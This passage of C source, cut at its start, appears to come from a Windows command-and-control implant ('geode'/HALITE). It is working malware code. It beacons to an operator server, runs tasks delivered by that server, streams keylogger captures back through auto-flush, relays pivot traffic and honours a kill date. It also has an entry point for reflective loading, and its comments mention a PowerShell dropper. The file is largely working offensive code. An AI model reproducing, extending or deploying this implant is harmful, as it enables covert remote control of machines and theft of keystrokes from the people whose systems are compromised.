            uint64_t received = 0;
            have_ack = 1;
            wire_reader ar;
            wire_reader_init(&ar, val, val_len);
            uint8_t atag;
            const void *aval;
            size_t aval_len;
            int arc;
            while ((arc = wire_next(&ar, &atag, &aval, &aval_len)) > 0) {
                arc = 0;
                if (atag == WIRE_ACK_STATUS) {
                    arc = wire_get_u8(aval, aval_len, &status);
                    ack_complete = (arc == 0 &&
                                    status == WIRE_ACK_STATUS_COMPLETE);
                } else if (atag == WIRE_ACK_RECEIVED) {
                    arc = wire_get_u64(aval, aval_len, &received);
                    ack_have_received = (arc == 0);
                }
                if (arc != 0) {
                    break;
                }
            }
            if (arc < 0) {
                rc = -1;
            }
            ack_received = received;
            break;
        }
        case WIRE_RS_RELAY: {
            /* RS_RELAY: the child's COMPLETE response frame for relay slot
             * rel_id - write it back to the waiting child socket (bounded
             * send timeout; a stale rel_id is ignored, the parent session
             * is unaffected). */
            uint64_t rel_id = 0;
            const void *rframe = NULL;
            size_t rframe_len = 0;
            wire_reader rr;
            wire_reader_init(&rr, val, val_len);
            uint8_t rtag;
            const void *rval;
            size_t rval_len;
            int rrc;
            while ((rrc = wire_next(&rr, &rtag, &rval, &rval_len)) > 0) {
                rrc = 0;
                if (rtag == WIRE_REL_ID) {
                    rrc = wire_get_u64(rval, rval_len, &rel_id);
                } else if (rtag == WIRE_REL_FRAME) {
                    rframe = rval;
                    rframe_len = rval_len;
                }
                if (rrc != 0) {
                    break;
                }
            }
            if (rrc < 0) {
                rc = -1;
            } else if (rel_id && rframe) {
                pivot_deliver(rel_id, rframe, rframe_len);
            }
            break;
        }
        case WIRE_RS_ERROR:
            {
                char *msg = wire_dup_str(val, val_len);
                if (msg) {
                    debug_log("server: %s", msg);
                    if (!g_error_surfaced) {
                        g_error_surfaced = 1;
                        char line[600];
                        pic_snprintf(line, sizeof(line),
                                     "geode: server error: %s\n", msg);
                        console_print(line);
                    }
                    xfree(msg);
                }
            }
            if (error_out) {
                *error_out = 1;
            }
            break;
        default:
            break; /* unknown tag: skipped by length */
        }
        if (rc != 0) {
            break;
        }
    }

    if (rc != 0) {
        /* Malformed outer stream (or OOM): drop what was parsed. */
        for (size_t i = 0; i < ntasks; i++) {
            wire_task_free(&tasks[i]);
        }
        xfree(tasks);
        xfree(new_id);
        xfree(new_key);
        return -1;
    }

    /* A registration response carries the minted identity: copy it into
     * the config so every later check-in authenticates normally. */
    if (new_id && new_key) {
        strncpy(g_cfg.agent_id, new_id, sizeof(g_cfg.agent_id) - 1);
        strncpy(g_cfg.agent_key, new_key, sizeof(g_cfg.agent_key) - 1);
        debug_log("registered as agent %s", g_cfg.agent_id);
    }
    xfree(new_id);
    xfree(new_key);

    apply_upload_ack(have_ack, ack_complete, ack_have_received,
                     ack_received);

    if (tasks_out) {
        *tasks_out = tasks;
    }
    if (ntasks_out) {
        *ntasks_out = ntasks;
    }
    return 0;
}

/* Runs one delivered task and queues its result. Returns 1 if the task was
 * a kill (caller should exit after the final report-only check-in). */
static int run_delivered_task(const wire_task *t)
{
#ifdef HALITE_DEBUG
    {
        const char *name = wire_task_type_name(t->type);
        debug_log("executing task '%s'", name ? name : "?");
    }
#endif

    /* sleep/kill are handled locally, everything else goes to tasks.c */
    if (t->type == WIRE_TASK_SLEEP) {
        g_local_sleep = sleep_seconds_clamp(t->seconds);
        g_local_jitter = jitter_pct_clamp(t->jitter);
        task_result r;
        memset(&r, 0, sizeof(r));
        r.task_id = t->task_id;
        r.status = WIRE_RESULT_DONE;
        r.exit_code = 0;
        r.stdout_str = xstrdup("beacon interval updated");
        wire_writer w;
        wire_writer_init(&w);
        if (result_to_record(&r, &w) == 0) {
            queue_result(t->task_id, w.buf, w.len);
        }
        xfree(w.buf);
        xfree(r.stdout_str);
        return 0;
    }
    if (t->type == WIRE_TASK_KILL) {
        task_result r;
        memset(&r, 0, sizeof(r));
        r.task_id = t->task_id;
        r.status = WIRE_RESULT_DONE;
        r.exit_code = 0;
        r.stdout_str = xstrdup("killed");
        wire_writer w;
        wire_writer_init(&w);
        if (result_to_record(&r, &w) == 0) {
            queue_result(t->task_id, w.buf, w.len);
        }
        xfree(w.buf);
        xfree(r.stdout_str);
        return 1;
    }

    task_result r;
    if (task_execute(t, t->count, &r) != 0) {
        return 0; /* allocation failure; nothing to report */
    }
    /* sysinfo results carry a freshly collected identity: attach it to the
     * next check-in so the server can refresh the agent's record. */
    strbuf ident = sysinfo_take_os_info();
    if (ident.len) {
        sb_free(&g_pending_os_info);
        g_pending_os_info = ident;
    }
    wire_writer w;
    wire_writer_init(&w);
    if (result_to_record(&r, &w) == 0) {
        queue_result(r.task_id, w.buf, w.len);
    }
    xfree(w.buf);
    task_result_free(&r);
    return 0;
}

/*
 * Keylogger auto-flush (docs/protocol.md "Keylogger"): while a capture
 * session is active with an interval, the delta since the last flush is
 * queued as a result against the task that STARTED it, once per beacon
 * cycle at most (keylog_pump gates on the interval). The server appends
 * each delta as that task's latest result; the client streams them into
 * the agent's console. Non-blocking: a plain memcpy of the delta.
 */
static void keylog_auto_flush(void)
{
    keylog_state st;
    if (!keylog_state_get(&st) || !st.task_id) {
        return;
    }
    strbuf sb;
    sb_init(&sb);
    if (!keylog_pump(&sb)) {
        sb_free(&sb);
        return;
    }
    task_result r;
    memset(&r, 0, sizeof(r));
    r.task_id = st.task_id;
    r.status = WIRE_RESULT_DONE;
    r.exit_code = 0;
    r.stdout_str = sb.data; /* NULL when the delta was empty (pump said no) */
    wire_writer w;
    wire_writer_init(&w);
    if (result_to_record(&r, &w) == 0) {
        queue_result(r.task_id, w.buf, w.len);
    }
    xfree(w.buf);
    sb_free(&sb); /* queue_result copied the serialized record already */
}

/* Applies the baked-in HALITE_* payload config (the server-side builder
 * passes -D flags). Command-line overrides layer on top in exe builds. */
static void config_apply_defaults(void)
{
    memset(&g_cfg, 0, sizeof(g_cfg));
    strncpy(g_cfg.host, HALITE_PIPE, sizeof(g_cfg.host) - 1);
    g_cfg.port = HALITE_PORT;
    g_cfg.payload_id = HALITE_PAYLOAD_ID;
    strncpy(g_cfg.agent_id, HALITE_AGENT_ID, sizeof(g_cfg.agent_id) - 1);
    strncpy(g_cfg.agent_key, HALITE_AGENT_KEY, sizeof(g_cfg.agent_key) - 1);
    strncpy(g_cfg.dns_domain, HALITE_DNS_DOMAIN, sizeof(g_cfg.dns_domain) - 1);
    strncpy(g_cfg.doh_url, HALITE_DOH_URL, sizeof(g_cfg.doh_url) - 1);
    g_cfg.kill_epoch = HALITE_KILL_EPOCH;
}

/*
 * Current UTC wall clock in epoch seconds, via GetSystemTime (GetTickCount64
 * alone only counts since boot, so it cannot express a wall-clock date).
 * Days-from-civil is Howard Hinnant's algorithm: shift the year so March
 * starts it (the leap day lands at the year's end), then fold whole
 * 400-year eras / 4-year / 100-year / 4-year spans into a day count since
 * 1970-01-01. Returns 0 when the clock read fails - callers treat that as
 * "not expired" (a stuck clock must not kill a live beacon).
 */
static uint64_t wall_clock_epoch(void)
{
    SYSTEMTIME st;
    if (!api.GetSystemTime || !api.GetSystemTime(&st)) {
        return 0;
    }
    int64_t y = st.wYear;
    unsigned int m = st.wMonth;
    if (m <= 2) {
        y--;
        m += 9;
    } else {
        m -= 3;
    }
    int64_t era = (y >= 0 ? y : y - 399) / 400;
    int64_t yoe = y - era * 400;                       /* [0, 399] */
    int64_t doy = (153 * (int64_t)m + 2) / 5
                  + (int64_t)st.wDay - 1;              /* [0, 365] */
    int64_t doe = yoe * 365 + yoe / 4 - yoe / 100
                 + doy;                                /* [0, 146096] */
    int64_t days = era * 146097 + doe - 719468;
    int64_t secs = days * 86400 + (int64_t)st.wHour * 3600
                  + (int64_t)st.wMinute * 60 + (int64_t)st.wSecond;
    return secs > 0 ? (uint64_t)secs : 0;
}

/*
 * Kill-date gate (HALITE_KILL_EPOCH, baked by the server from the payload's
 * kill_date): once the UTC wall clock REACHES the epoch the implant exits
 * cleanly - no farewell check-in, matching Cobalt Strike's "exits if it
 * wakes up on or after" behavior. 0 disables the check.
 */
static int kill_date_expired(void)
{
    if (!g_cfg.kill_epoch) {
        return 0;
    }
    uint64_t now = wall_clock_epoch();
    return now != 0 && now >= g_cfg.kill_epoch;
}

/* The beacon loop proper: everything after startup (API table, heap,
 * identity seeding). Returns on the kill task or once the kill date is
 * reached; otherwise runs forever. Shared by the exe entry and the PIC
 * entry thread. */
static int beacon_loop(void)
{
    srand((unsigned)api.GetTickCount64() ^ api.GetCurrentProcessId());

    /* One-time transport setup (Winsock for both transports today). A
     * failure is not fatal: check-ins simply retry until it recovers. */
    const implant_transport *tp0 = transport_current();
    if (tp0->init && tp0->init() != 0) {
        debug_log("%s transport init failed", tp0->name);
    }

    if (g_cfg.agent_id[0]) {
        debug_log("beaconing to %s:%d as %s via %s", g_cfg.host, g_cfg.port,
                  g_cfg.agent_id, transport_current()->name);
    } else {
        debug_log("beaconing to %s:%d via %s (payload %llu, registering on first check-in)",
                  g_cfg.host, g_cfg.port, transport_current()->name,
                  (unsigned long long)g_cfg.payload_id);
    }

    /* Collect identity up front: it rides the FIRST check-in, which is
     * where the server initializes the agent record (hostname, process,
     * etc.). A collection failure only delays that initialization. */
    if (build_identity(&g_pending_os_info) != 0) {
        debug_log("identity collection failed; retrying on next sysinfo");
    }

    int killed = 0;
    int first_reported = 0;
    for (;;) {
        /* Kill-date gate: checked at startup (this is the first iteration)
         * and at the top of every cycle - exit cleanly on/after the baked
         * epoch, no farewell check-in. */
        if (kill_date_expired()) {
            debug_log("kill date reached; exiting");
            return 0;
        }

        /* ---- check-in ---- */
        size_t body_len = 0;
        int upload_mode = 0;
        uint8_t *body = build_checkin_body(&body_len, &upload_mode, 0);
        if (!body) {
            debug_log("out of memory building check-in");
            sleep_current()->sleep_ms(5000);
            continue;
        }

        transport_response resp = {0, NULL, 0};
        int rc = transport_current()->post(&g_cfg, body, body_len,
                                           g_cfg.agent_key, &resp);
        int acknowledged = (rc == 0 && resp.status == 200);
        if (!first_reported) {
            /* One visible line on the FIRST attempt: a bare (non-debug)
             * payload that fails silently is indistinguishable from a
             * process that never started. */
            first_reported = 1;
            if (acknowledged) {
                console_print("geode: first check-in acknowledged; beaconing\n");
            } else {
                char msg[160];
                pic_snprintf(msg, sizeof(msg),
                             "geode: first check-in failed (rc=%d status=%d); "
                             "retrying\n",
                             rc, resp.status);
                console_print(msg);
            }
        }
        xfree(body);

        /* Parse the response FIRST: acknowledgement depends on the
         * VALIDATED response content, not mere frame receipt. A
         * malformed frame or an RS_ERROR record is a non-acknowledgement
         * on every transport (TCP/DNS raw frames carry no HTTP-like
         * status - the server signals failure with RS_ERROR), so the
         * pending results and relays stay queued for the retry instead
         * of being freed as "delivered". */
        wire_task *tasks = NULL;
        size_t ntasks = 0;
        int saw_error = 0;
        int parsed = handle_checkin_response(&resp, &tasks, &ntasks, &saw_error);
        int full_ack = acknowledged && parsed == 0 && !saw_error;
        if (full_ack && !upload_mode) {
            /* Success: the server now has the pending results the frame
             * actually carried. In upload mode the uploaded result stays
             * queued until the ack says the upload completed (applied
             * with the rest of the response above). */
            clear_pending();
            /* Same for the relay frames the frame carried (pivot.c keeps
             * the slot sockets alive until their RS_RELAY reply arrives
             * or the sweep reaps the orphan). */
            pivot_ack_relays(g_sent_relay_ids, g_sent_relay_count);
        }
        /* On failure the pending results stay queued for the next attempt. */
        transport_current()->free_response(&resp);

        if (!full_ack) {
            if (!acknowledged) {
                debug_log("check-in failed (rc=%d status=%d), retrying", rc,
                          resp.status ? resp.status : 0);
            } else if (parsed != 0) {
                debug_log("check-in response malformed, retrying");
            } else {
                debug_log("server reported an error frame; results stay "
                          "queued, retrying");
            }
            sleep_with_jitter(5, 0);
            continue;
        }

        /* ---- execute tasks ---- */
        for (size_t i = 0; i < ntasks; i++) {
            if (run_delivered_task(&tasks[i])) {
                killed = 1;
                break;
            }
        }
        for (size_t i = 0; i < ntasks; i++) {
            wire_task_free(&tasks[i]);
        }
        xfree(tasks);

        /* keylog auto-flush deltas ride this cycle's pending results */
        keylog_auto_flush();

        /* Reap pivot slots whose reply never arrived (orphaned carrying
         * check-in, or a frame stuck behind a failing transport). */
        pivot_sweep();

        if (killed) {
            /* One final report-only check-in carrying the kill result:
             * a NORMAL (non-upload) frame - an in-flight chunked upload
             * would otherwise carry a slice instead of the queue
             * (build_checkin_body(final=1) abandons the partial upload;
             * the server dedupes uploads by offset, so a later restart
             * simply re-sends it). Pending state is cleared only after
             * a validated acknowledgement, like every other check-in. */
            size_t len2 = 0;
            uint8_t *body2 = build_checkin_body(&len2, NULL, 1);
            if (body2) {
                transport_response resp2 = {0, NULL, 0};
                int rc2 = transport_current()->post(&g_cfg, body2, len2,
                                                    g_cfg.agent_key, &resp2);
                wire_task *t2 = NULL;
                size_t n2 = 0;
                int saw_err2 = 0;
                int parsed2 = handle_checkin_response(&resp2, &t2, &n2,
                                                      &saw_err2);
                for (size_t i = 0; i < n2; i++) {
                    wire_task_free(&t2[i]);
                }
                xfree(t2);
                if (rc2 == 0 && resp2.status == 200 && parsed2 == 0 &&
                    !saw_err2) {
                    debug_log("kill reported (status %d)", resp2.status);
                    clear_pending();
                    pivot_ack_relays(g_sent_relay_ids, g_sent_relay_count);
                } else {
                    debug_log("kill report unacknowledged (rc=%d status=%d)",
                              rc2, resp2.status);
                }
                xfree(body2);
                transport_current()->free_response(&resp2);
            }
            debug_log("exiting");
            return 0;
        }

        /* checkin_delay (malleable profile): extra seconds added to the
         * base sleep before the next check-in, applied before jitter. */
        sleep_with_jitter(g_local_sleep + HALITE_PROFILE_CHECKIN_DELAY,
                          g_local_jitter);
    }
}

#ifndef HALITE_PIC
/*
 * Exe entry - two shapes, one body. Command-line overrides layer over the
 * baked config:
 *   usage: geode [host] [port] [agent_id] [agent_key] [payload_id] [kill_epoch]
 *
 * HALITE_NO_CRT (what the Makefile builds): exe_entry IS the PE entry
 * point - no mingw startup runs ahead of it (its first malloc would beat
 * api_init), and there is no argv, so the command tail is tokenized out
 * of GetCommandLineA. Without HALITE_NO_CRT (the native test rig, POSIX
 * libc) it is a classic main(argv).
 */

/* Set by the NO_CRT command-line tokenizer when a token outgrew its
 * buffer (the native rig's argv never overflows). */
static int g_cmd_tok_overflow = 0;

static int implant_run(int argc, char **argv)
{
    if (api_init() != 0) {
        console_print("geode: import resolution failed\n");
        return 1;
    }
    pic_alloc_init();

    config_apply_defaults();

    if (argc > 1) {
        strncpy(g_cfg.host, argv[1], sizeof(g_cfg.host) - 1);
    }
    if (argc > 2) {
        g_cfg.port = atoi(argv[2]);
    }
    if (g_cfg.port <= 0 || g_cfg.port > 65535) {
        g_cfg.port = 3000;
    }
    if (argc > 3) {
        strncpy(g_cfg.agent_id, argv[3], sizeof(g_cfg.agent_id) - 1);
    }
    if (argc > 4) {
        strncpy(g_cfg.agent_key, argv[4], sizeof(g_cfg.agent_key) - 1);
    }
    if (argc > 5) {
        /* Numeric inputs are parsed signed and validated: a negative
         * atoll used to wrap into a distant-future payload id / kill
         * epoch instead of being rejected. */
        long long pid = atoll(argv[5]);
        if (pid < 0) {
            char msg[320];
            pic_snprintf(msg, sizeof(msg),
                         "geode: warning: negative payload_id '%s' ignored\n",
                         argv[5]);
            console_print(msg);
            pid = 0;
        }
        g_cfg.payload_id = (uint64_t)pid;
    }
    /* Kill-epoch override for manual testing (0 clears a baked date). */
    if (argc > 6) {
        long long ke = atoll(argv[6]);
        if (ke < 0) {
            char msg[320];
            pic_snprintf(msg, sizeof(msg),
                         "geode: warning: negative kill_epoch '%s' cleared\n",
                         argv[6]);
            console_print(msg);
            ke = 0;
        }
        g_cfg.kill_epoch = (uint64_t)ke;
    }
    /* An identity is BOTH or NEITHER: agent_id without agent_key (or
     * the reverse) passed the usage gate but every check-in 401'd -
     * the server treats a present-but-empty key as wrong. Fall back
     * to payload-id registration when the pair is incomplete. */
    if ((g_cfg.agent_id[0] && !g_cfg.agent_key[0]) ||
        (!g_cfg.agent_id[0] && g_cfg.agent_key[0])) {
        console_print("geode: warning: agent_id/agent_key must be given "
                      "as a pair; ignoring the incomplete identity\n");
        g_cfg.agent_id[0] = '\0';
        g_cfg.agent_key[0] = '\0';
    }

    if ((!g_cfg.agent_id[0] || !g_cfg.agent_key[0]) && g_cfg.payload_id <= 0) {
        char msg[512];
        pic_snprintf(msg, sizeof(msg),
                     "usage: %s [host] [port] [agent_id] [agent_key] "
                     "[payload_id] [kill_epoch]\n"
                     "  baked-in defaults: host=%s port=%d payload_id=%llu\n"
                     "  (no identity baked in and no payload_id: nothing to beacon with)\n",
                     argv[0], HALITE_HOST, HALITE_PORT,
                     (unsigned long long)HALITE_PAYLOAD_ID);
        console_print(msg);
        return 2;
    }
    if (g_cmd_tok_overflow) {
        /* Surface it: a silently truncated token would beacon with a
         * mangled host/id/key instead of failing loudly. */
        console_print("geode: warning: an overlong command-line token was "
                      "clipped\n");
    }

    return beacon_loop();
}

#ifdef HALITE_NO_CRT
/*
 * Splits the command tail into argv-style tokens (argv[0] = program
 * path) following the Windows command-line quoting rules the C runtime
 * itself uses (the old whitespace-only splitter broke the PowerShell
 * dropper whenever the temp path contained spaces, and silently
 * truncated overlong tokens):
 *
 *   - space/tab separate tokens OUTSIDE double quotes; a quoted run is
 *     one token even when it holds separators ("" is a legal EMPTY
 *     token - the README's placeholder examples depend on it);
 *   - a backslash run before a quote: 2k backslashes emit k literal
 *     backslashes and TOGGLE quoting; 2k+1 emit k backslashes and a
 *     LITERAL quote; backslashes elsewhere are literal.
 *
 * Tokens longer than the buffer are not silently truncated: the tail is
 * still consumed (so quoting stays balanced) and *overflow reports it -
 * implant_run warns instead of beaconing with a mangled config value.
 */
#define CMD_TOK_MAX 256

static int cmd_tokenize(char *cmd, char *argv[], char bufs[][CMD_TOK_MAX],
                        int max)
{
    int n = 0;
    int in_quote = 0;
    char *p = cmd;
    g_cmd_tok_overflow = 0;

    for (;;) {
        if (!in_quote) {
            while (*p == ' ' || *p == '\t') {
                p++;
            }
            if (!*p) {
                break;
            }
        }
        if (n >= max) {
            /* More tokens than we can hold: consume and discard the
             * rest (quoting still toggled, so the tail stays balanced). */
            while (*p && (in_quote || (*p != ' ' && *p != '\t'))) {
                if (*p == '"') {
                    in_quote = !in_quote;
                }
                p++;
            }
            g_cmd_tok_overflow = 1;
            continue;
        }
        char *dst = bufs[n];
        size_t o = 0;
        int started = 0;
        while (*p && (started || in_quote || (*p != ' ' && *p != '\t'))) {
            started = 1;
            size_t back = 0;
            while (p[back] == '\\') {
                back++;
            }
            if (p[back] == '"') {
                /* Backslash run before a quote: see the rule above. */
                for (size_t i = 0; i < back / 2; i++) {
                    if (o + 1 < sizeof(bufs[0])) {
                        dst[o++] = '\\';
                    } else {
                        g_cmd_tok_overflow = 1;
                    }
                }
                if (back & 1) {
                    if (o + 1 < sizeof(bufs[0])) {
                        dst[o++] = '"';
                    } else {
                        g_cmd_tok_overflow = 1;
                    }
                    p += back + 1;
                } else {
                    in_quote = !in_quote;
                    p += back + 1;
                }
                continue;
            }
            if (back) {
                /* Literal backslash run (not before a quote). */
                for (size_t i = 0; i < back; i++) {
                    if (o + 1 < sizeof(bufs[0])) {
                        dst[o++] = '\\';
                    } else {
                        g_cmd_tok_overflow = 1;
                    }
                }
                p += back;
                continue;
            }
            char c = *p++;
            if (c == '"') {
                in_quote = !in_quote;
                continue;
            }
            if (o + 1 < sizeof(bufs[0])) {
                dst[o++] = c;
            } else {
                g_cmd_tok_overflow = 1;
            }
        }
        dst[o] = '\0';
        argv[n++] = dst;
        if (!*p) {
            break; /* end of tail (an unbalanced quote has nothing left) */
        }
    }
    return n;
}

void exe_entry(void)
{
    static char bufs[7][CMD_TOK_MAX];
    char *argv[7] = {0};
    char *cmd = GetCommandLineA();
    int argc = cmd ? cmd_tokenize(cmd, argv, bufs, 7) : 0;
    if (!argc) {
        argv[0] = (char *)"geode";
        argc = 1;
    }
    ExitProcess((UINT)implant_run(argc, argv));
}

#if defined(__i386__)
/* i386's ABI prefixes every C symbol with an underscore; expose the
 * undecorated spelling too, so one -Wl,-e works for both architectures. */
__asm__(".globl exe_entry\n\t.set exe_entry, _exe_entry");
#endif
#else /* native test rig: POSIX libc */
int main(int argc, char **argv)
{
    return implant_run(argc, argv);
}
#endif /* HALITE_NO_CRT */
#else
/*
 * PIC entry (HALITE_PIC): the manual-map/reflective-loader contract. The
 * loader calls this function pointer once the blob is mapped; it resolves
 * imports, spawns the beacon on its OWN thread (the caller's stack/
 * apartment assumptions are unknown) and returns immediately.
 */
static DWORD WINAPI beacon_thread(LPVOID arg)
{
    (void)arg;
    beacon_loop();
    return 0;
}

void pic_main(void)
{
    if (api_init() != 0) {
        return;
    }
    pic_alloc_init();
    config_apply_defaults();
    api.CreateThread(NULL, 0, beacon_thread, NULL, 0, NULL);
    /* Detached: the beacon owns its allocations for the process lifetime. */
}
#endif /* HALITE_PIC */
